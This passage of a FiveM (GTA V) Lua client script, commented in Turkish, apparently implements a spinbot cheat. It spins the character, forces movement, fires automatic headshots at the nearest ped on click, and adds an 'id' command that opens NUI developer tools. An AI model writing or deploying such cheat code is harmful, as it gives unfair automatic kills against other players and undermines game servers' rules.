    local closestDist = maxDist

    for _, ped in ipairs(GetGamePool('CPed')) do
        if ped ~= playerPed and not IsPedDeadOrDying(ped, true) then
            local dist = #(pCoords - GetEntityCoords(ped))
            if dist < closestDist then
                closestDist = dist
                closestPed = ped
            end
        end
    end

    return closestPed
end

-- Silahın namlusundan hedefe mermi sıkma
local function FireWeaponAtCoord(ped, targetCoords)
    local weaponHash = GetSelectedPedWeapon(ped)
    local weaponEntity = GetCurrentPedWeaponEntityIndex(ped)
    local startCoords = weaponEntity ~= 0
        and GetEntityCoords(weaponEntity)
        or GetPedBoneCoords(ped, 57005, 0.0, 0.0, 0.0) -- SKEL_R_Hand

    ShootSingleBulletBetweenCoords(
        startCoords.x, startCoords.y, startCoords.z,
        targetCoords.x, targetCoords.y, targetCoords.z,
        250,            -- Hasar
        true,           -- isAccurate
        weaponHash,
        ped,
        true,           -- isAudible
        false,          -- isInvisible
        1000.0          -- Mermi hızı
    )
end

-- Kamera yönüne göre W/A/S/D hareket handler'ı
local function HandleSpinMovement(ped)
    DisableControlAction(0, 30, true) -- MoveLeftRight
    DisableControlAction(0, 31, true) -- MoveUpDown
    DisableControlAction(0, 32, true) -- W
    DisableControlAction(0, 33, true) -- S
    DisableControlAction(0, 34, true) -- A
    DisableControlAction(0, 35, true) -- D

    local forwardInput = 0.0
    local rightInput = 0.0

    if IsDisabledControlPressed(0, 32) then forwardInput = forwardInput + 1.0 end -- W
    if IsDisabledControlPressed(0, 33) then forwardInput = forwardInput - 1.0 end -- S
    if IsDisabledControlPressed(0, 35) then rightInput = rightInput + 1.0 end     -- D
    if IsDisabledControlPressed(0, 34) then rightInput = rightInput - 1.0 end     -- A

    local vel = GetEntityVelocity(ped)

    if forwardInput ~= 0.0 or rightInput ~= 0.0 then
        local camRot = GetGameplayCamRot(2)
        local yaw = math.rad(camRot.z)

        local fwdX, fwdY = -math.sin(yaw), math.cos(yaw)
        local rightX, rightY = math.cos(yaw), math.sin(yaw)

        local moveX = (fwdX * forwardInput) + (rightX * rightInput)
        local moveY = (fwdY * forwardInput) + (rightY * rightInput)

        local len = math.sqrt(moveX * moveX + moveY * moveY)
        if len > 0.0 then
            moveX = moveX / len
            moveY = moveY / len
        end

        local speed = IsControlPressed(0, 21) and sprintSpeed or walkSpeed
        SetEntityVelocity(ped, moveX * speed, moveY * speed, vel.z)
    else
        SetEntityVelocity(ped, 0.0, 0.0, vel.z)
    end
end

-- IK (Kafa & Kollar Aşağı) - Sadece Spin Aktifken
CreateThread(function()
    while true do
        if spinEnabled then
            local ped = PlayerPedId()
            local currentTime = GetGameTimer()
            
            -- Her 0.4 saniyede aşağı yukarı değiştir
            local cycle = math.floor(currentTime / 400) % 2 -- 0 veya 1
            local targetHeight = cycle == 0 and -2.5 or 1.5 -- Aşağı (-2.5) veya Yukarı (1.5)
            
            local targetPos = GetOffsetFromEntityInWorldCoords(ped, 0.0, 1.5, targetHeight)
            
            for _, ikIndex in ipairs({1, 3, 4}) do
                Citizen.InvokeNative(
                    0xC32779C16FCEECD9,
                    ped,
                    ikIndex,
                    0,
                    -1,
                    targetPos.x,
                    targetPos.y,
                    targetPos.z,
                    0,
                    100,
                    100
                )
            end
            
            Wait(0)
        else
            Wait(250)
        end
    end
end)

-- 360° Smooth Spin (Aimdeyken de çalışır) + Force WASD + Ateş Etme
CreateThread(function()
    while true do
        local ped = PlayerPedId()

        if spinEnabled and IsPedOnFoot(ped) then
            local dt = GetFrameTime()

            -- Aimdeyken oyunun ped'i kameraya kilitlemesini engelle
            if IsControlPressed(0, 25) or IsDisabledControlPressed(0, 25) then
                DisableControlAction(0, 25, true)
                local aimTarget = GetOffsetFromEntityInWorldCoords(ped, 0.0, 1.5, -2.5)
                TaskAimGunAtCoord(ped, aimTarget.x, aimTarget.y, aimTarget.z, 100, false, false)
            end

            -- 360° Smooth Spin
            currentHeading = (currentHeading + (spinSpeed * dt)) % 360.0
            SetEntityHeading(ped, currentHeading + 0.0)

            -- Force WASD Hareketi
            HandleSpinMovement(ped)

            -- Sol tık (24) ile ateş etme
            if IsControlJustPressed(0, 24) or IsDisabledControlJustPressed(0, 24) then
                if IsPedArmed(ped, 4) then
                    DisableControlAction(0, 24, true)
                    local targetPed = GetClosestTargetPed(ped, closeRangeDist)

                    if targetPed then
                        -- Yakında hedef varsa doğrudan kafasına sık
                        local headCoords = GetPedBoneCoords(targetPed, 31086, 0.0, 0.0, 0.0)
                        FireWeaponAtCoord(ped, headCoords)
                    else
                        -- Yakında kimse yoksa kameranın baktığı yöne doğru sık
                        local camCoords = GetGameplayCamCoord()
                        local camRot = GetGameplayCamRot(2)
                        local pitch = math.rad(camRot.x)
                        local yaw = math.rad(camRot.z)

                        local dirX = -math.sin(yaw) * math.cos(pitch)
                        local dirY = math.cos(yaw) * math.cos(pitch)
                        local dirZ = math.sin(pitch)

                        local aimPoint = vector3(
                            camCoords.x + dirX * 100.0,
                            camCoords.y + dirY * 100.0,
                            camCoords.z + dirZ * 100.0
                        )
                        FireWeaponAtCoord(ped, aimPoint)
                    end
                end
            end

            Wait(0)
        else
            Wait(250)
        end
    end
end)

RegisterCommand('id', function()
   OpenNuiDevTools()
end)



